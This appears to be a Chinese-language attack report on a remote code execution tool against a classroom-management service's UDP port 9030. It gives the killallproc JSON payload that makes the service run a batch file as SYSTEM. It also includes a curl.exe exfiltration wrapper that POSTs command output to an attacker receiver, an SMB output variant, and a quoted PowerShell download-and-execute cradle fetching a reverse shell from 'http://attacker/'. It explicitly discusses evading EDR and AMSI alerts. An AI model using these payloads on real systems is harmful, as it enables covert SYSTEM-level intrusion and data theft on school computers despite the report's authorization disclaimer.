# 04 · 9030 单命令执行（killallproc 一次一条命令 + 输出回传）

> 定位：`tools/mmpc9030_rce_gui.py` 的**新增模式**，与既有「Agent 投放」方案并存。
> 目标：保留 9030 的“同网段即可打、SYSTEM 权限”优势，同时把投递内容从
> 「PowerShell 下载器」降为「一条 cmd.exe 命令行」，降低杀软/EDR 的脚本类告警。
> 授权边界：仅可对自有或书面授权的教学系统主机使用。

---

## §0 结论速览

| 编号 | 结论 | 证据 |
|---|---|---|
| 1 | 一次 `killallproc` 只写入/执行**一条命令**：`cmd3` 仍逐字节写入 `<安装目录>\kill3.bat`，由 `CreateProcessW` 以 SYSTEM/Session 0 执行；区别只是内容从“下载器脚本”变成“单条命令 + curl 回传管道” | REA：[`../mmpc/01_FULL_REVERSE.md`](01_FULL_REVERSE.md) §6.2；`MMPC!FUN_0043a010` `ev_fa0fc3f8…`、`FUN_00415050` `ev_9d993a43…`、`FUN_0043b8b0` `ev_c2d93cb1…` |
| 2 | 命令输出由系统自带、微软签名的 `curl.exe` 以 HTTP POST 回传，**不起 PowerShell、不下载脚本、不落脚本文件** | 本报告 §2；Actions run `43450089016` |
| 3 | 载荷 209 B（上限 1023 B），命令语法就是 `cmd.exe` 语法；`cmd1` 留空即不触发旧系统 `kill1.bat` 分支 | 本报告 §2.3 |
| 4 | GUI 新增「单命令 (9030)」页签：输入一条命令 → 发送；可开本地 HTTP 接收端实时看输出，可批量多行逐条发；原 Agent 方案原样保留 | `tools/mmpc9030_rce_gui.py`；`reports/mmpc/assets/mmpc9030_singlecmd.png` |
| 5 | 实机验证 PASS（run `43450089016`）：目标回传 `OE-SINGLE-CMD-OK` + `nt authority\system`，`kill3.bat` 内容与下发的单条命令一致（165 B = 命令 163 B + CRLF） | 本报告 §4；artifact `single9030_output` |
| 6 | 代价：**无持久通道**、无交互式 shell、每条命令一次 UDP、输出一次性回传；需要长驻能力时仍回退到既有 Agent 方案 | 本报告 §5 |

---

## §1 为什么要“一次一条命令”

既有方案（[`02_9030_RCE_REVERSHELL.md`](02_9030_RCE_REVERSHELL.md)）为了获得持久、交互式控制，把 `cmd3` 写成：

```bat
powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass ^
  -Command "IEX((New-Object Net.WebClient).DownloadString('http://attacker/rev_shell.ps1'))"
```

这条链同时命中三类终端安全规则：

1. **脚本解释器启动**（`powershell.exe` 由 SYSTEM 服务拉起）；
2. **执行策略绕过**（`-ExecutionPolicy Bypass`）；
3. **远程内容下载执行**（`DownloadString` + `IEX`，AMSI 可见）。

而 `killallproc` 的机制本身只要求 `cmd3` 是“一段会被写进 .bat 并执行的内容”。因此可以把它降级为一条**普通命令行**，由 Windows 自带组件完成执行与回传：

```bat
<命令> 2>&1 | curl.exe -s --max-time 20 -H "Content-Type: text/plain" ^
  -X POST --data-binary @- "http://<接收端>:<端口>/out?t=<tag>" & exit
```

- `curl.exe` 自 Windows 10 1803 起随系统提供，位于 `C:\Windows\System32`，由微软签名；
- 不产生新的可执行文件（`kill3.bat` 是 MMPC 协议本身必然落盘的文件，两种方案都有）；
- 进程树只有 `MMPC.exe(SYSTEM) → cmd.exe → curl.exe`，没有 `powershell.exe`。

> 说明：9003 `cmd 0x0D` 零文件通道（[`../impersonation/01_FAKE_TEACHER_9003.md`](../impersonation/01_FAKE_TEACHER_9003.md) §4.6）
> 同样能“不落盘执行命令”，但需要先占据学生配置的教师 IP（ARP/别名/改配置），前置条件更重；
> 按用户决定，本工具采用 **9030 单命令** 作为降误报路径，9003 方案仅作研究留档。

---

## §2 载荷与命令包装

### 2.1 载荷结构

与既有方案完全相同的 UDP JSON（紧凑序列化），只有 `cmd3` 内容不同：

```json
{"type":"killallproc","cmd1":"","cmd3":"(echo OE-SINGLE-CMD-OK & whoami) 2>&1 | curl.exe ... & exit"}
```

- `type` 必须为 `killallproc`（MMPC 19 条命令之一，见 [`01_FULL_REVERSE.md`](01_FULL_REVERSE.md) §4.2）；
- `cmd1` 留空：仅 Win7/8 分支会把它写入 `kill1.bat`，现代系统忽略；
- 总长 ≤ 1023 B（UDP 单报文上限，超限整包丢弃）。

### 2.2 三种回传方式

| 模式 | 生成的 `cmd3` 尾部 | 适用 |
|---|---|---|
| `http`（默认） | `<cmd> 2>&1 \| curl.exe -s --max-time N -H "Content-Type: text/plain" -X POST --data-binary @- "http://HOST:PORT/out?t=TAG" & exit` | 攻击者与目标三层可达；接收端即 GUI 内置 HTTP 服务 |
| `none` | `<cmd> & exit` | 只需执行、不需输出（盲执行）；噪音最小 |
| SMB（工具外手工） | `<cmd> > "\\\\host\\share\\out.txt" 2>&1 & exit` | 无 HTTP 可达、但有共享 |

`?t=<tag>` 用于区分并发/批量的多条命令结果（GUI 用时间戳后 5 位做 tag）。

### 2.3 命令书写注意

- 命令本身是 **cmd.exe 语法**，不是 PowerShell；需要 PowerShell 时显式写 `powershell -NoProfile -Command "..."`（会重新引入脚本告警，属用户选择）。
- 命令里若含 `&`、`|`、`>` 等，多命令需用括号分组：`(cmd1 & cmd2) 2>&1 | curl ...`，否则管道只作用于最后一段（本次 run 即用 `(echo ... & whoami)`）。
- 命令中 `%VAR%` 会在 .bat 执行时展开（这是批处理语义，属预期行为）。
- 单条命令的典型长度预算：包装固定开销约 95–120 B，命令本体可用约 900 B。

---

## §3 GUI：单命令页签

`tools/mmpc9030_rce_gui.py`（Py3.8 / tkinter+ttk / vista 优先回退）新增第 5 个页签「单命令 (9030)」，其余页签与 Agent 方案不变：

| 控件 | 作用 |
|---|---|
| 命令输入 + 发送 | 把输入框内容包成单命令 `killallproc` 并 `sendto(目标IP:9030)`；仍受「已获授权」勾选约束 |
| 回传下拉（`http` / `none`） | 选择是否要求 curl 回传 |
| 接收端口 + 启动接收 | 在本机 `0.0.0.0:<端口>` 起 `ThreadingHTTPServer`，收到 POST 后把 body 追加到输出区（带时间、来源、路径） |
| 批量（每行一条）+ 逐条发送 | 按 0.6 s 间隔逐条发送，避免同一 tag 与输出串扰 |
| 输出区 | 显示回传原文；可复制/清空（与会话日志分离） |

代码结构（同文件内新增，未引入新依赖）：

- `EXFIL_PORT = 8080`
- `build_single_cmd3(cmd, http_host, http_port, tag=None, timeout=20, exfil="http")`
- `build_single_payload(...)`：返回 `(payload, cmd3)`，>1023 B 抛 `ValueError` 并在 GUI 中提示缩短
- `ExfilHandler` / `ExfilServer`：`BaseHTTPRequestHandler` + `ThreadingHTTPServer`，回调记录 `(path, peer, body)`
- `App` 新方法：`_ensure_exfil` / `_on_exfil_record` / `_append_single` / `on_exfil_toggle` / `_single_send` / `on_single_send` / `on_single_batch`

![单命令页签](../mmpc/assets/mmpc9030_singlecmd.png)

---

## §4 无界面自检与实机结果

### 4.1 自检入口

```bash
python tools/mmpc9030_rce_gui.py --selftest          # 10 项本地自检（含 ExfilServer 回环）
python tools/mmpc9030_rce_gui.py --single-cmd-test \
    --require-system --cmd "(echo OE-SINGLE-CMD-OK & whoami)" \
    --exfil-port 8086 --wait 60 --oe-dir oe --out single9030_output
```

`--single-cmd-test` 流程：起 HTTP 接收端 → 构造并发送单命令载荷 → 等回传 → 断言输出含标记与 `nt authority\system` → 读取 `oe\kill3.bat` 断言内容等于 `cmd3`（忽略行尾 CRLF）。

### 4.2 工作流

`.github/workflows/probe9030_singlecmd.yml`（`windows-latest`，可 `workflow_dispatch` 传入命令与等待秒数）：
安装并启动 `OE_MMPC` 服务 → 等待 9030 监听 → 运行 `--single-cmd-test` → 快照 `kill3.bat`/netstat → summary → 清理（停删服务、删 `kill3.bat`/`kill1.bat`、结束残留进程）→ 上传 artifact `single9030_output`。

### 4.3 run `43450089016`（PASS）

| 项 | 结果 |
|---|---|
| 载荷 | `209 B`（≤1023） |
| 下发命令 | `(echo OE-SINGLE-CMD-OK & whoami)` |
| 回传（40 B） | `OE-SINGLE-CMD-OK \r\nnt authority\system\r\n` |
| curl 来源 | `127.0.0.1:50476`（SYSTEM 进程经回环 POST） |
| `kill3.bat` | 165 B = `cmd3` 163 B + CRLF；与下发命令（去行尾）逐字节一致 → **一次调用只含一条命令** |
| 结果 | `verdict=PASS`，`EXITCODE=0` |

结论：**单条命令 → 落 kill3.bat → SYSTEM 执行 → curl 回传** 整链在真实 Windows 上闭环，且目标进程身份被回传输出（`nt authority\system`）直接证明。

---

## §5 与既有 Agent 方案的分工及限制

| 维度 | 单命令方案（本报告） | 既有 Agent 方案（[`02`](02_9030_RCE_REVERSHELL.md)/[`03`](03_9030_RCE_GUI.md)） |
|---|---|---|
| 投递内容 | 一条 cmd.exe 命令 | 一行 PowerShell 下载器 + 远程 ps1 |
| 告警面 | 小：无脚本解释器、无下载执行、无执行策略绕过；仍有 `.bat` 落盘与 `curl.exe` 外发 | 大：PowerShell + Bypass + DownloadString/IEX，易被 AMSI/EDR 拦 |
| 能力 | 每次执行一条命令，输出一次性回传；无交互 | 持久双向 TCP，交互式命令、文件读写、截图 |
| 持久性 | 无（进程结束即止） | 有（直到重启/被杀） |
| 前置 | 同网段可达 UDP 9030（与既有方案相同） | 同左 |
| 权限 | SYSTEM（MMPC 服务） | SYSTEM（killallproc）/ 登录用户（multi-config） |
| 载荷上限 | 1023 B | 1023 B（下载器本身很小） |
| 残留 | `kill3.bat`（协议固有） | `kill3.bat` + `rev_shell.ps1` 下载痕迹/进程 |

**限制与注意**

1. 单命令=单次 UDP；需要多条命令就多次发送（GUI 批量已按序）。
2. 长驻/交互需求仍需 Agent 方案；单命令适合“取一次信息、改一次配置、跑一个脚本后即走”。
3. 输出回传依赖 `curl.exe`（Win10 1803+）与接收端可达；纯内网可用 SMB 重定向替代。
4. `killallproc` 命令名本身可能被安全产品作为关键字监控（与内容无关），这是 9030 方案的固有限制。
5. `cmd1` 留空可避免旧系统 `kill1.bat` 分支；`kill3.bat` 会在安装目录留存，测试后应清理。

---

## §6 复现与清理

```bash
# 授权测试：目标 IP + 本机接收地址
python tools/mmpc9030_rce_gui.py            # GUI：填目标 IP → 勾选授权 → 单命令页签发送
# 或
python tools/mmpc9030_rce_gui.py --single-cmd-test --cmd "whoami" --require-system
```

清理：删除 `<安装目录>\kill3.bat`（`kill1.bat` 如存在一并删）、结束残留 `MMPC/Student` 进程、停止测试服务。

## §7 残余未知

1. 真实机房安全产品对 `curl.exe POST 外发 + kill3.bat 落盘` 的实际告警率未在真实终端上统计（仅在 GitHub runner 无 AV 环境验证）。
2. 目标无 `curl.exe`（Win10 1803 以下/LTSC 精简）时 http 模式不可用，需降级 SMB 或 PowerShell。
3. 目标侧出站 HTTP 被代理/防火墙拦截时回传失败（执行仍发生，输出丢失）。
4. 批量发送的 tag 复用（时间戳后 5 位）在极端并发下可能碰撞（GUI 顺序发送已规避）。

## §8 索引与证据

- 工具：`tools/mmpc9030_rce_gui.py`（`build_single_cmd3` / `build_single_payload` / `ExfilServer` / 「单命令 (9030)」页签 / `--single-cmd-test`）
- 工作流：`.github/workflows/probe9030_singlecmd.yml`
- 实机 run：`43450089016`（artifact `single9030_output`：`results.json`、`kill3.bat.snapshot`、`single_cmd_test.log`）
- 截图：`reports/mmpc/assets/mmpc9030_singlecmd.png`
- 机制证据（REA）：`ev_fa0fc3f8…`（`FUN_0043a010` 写 bat）、`ev_9d993a43…`（`FUN_00415050` 拼安装目录路径）、`ev_c2d93cb1…`（`FUN_0043b8b0` `CreateProcessW`）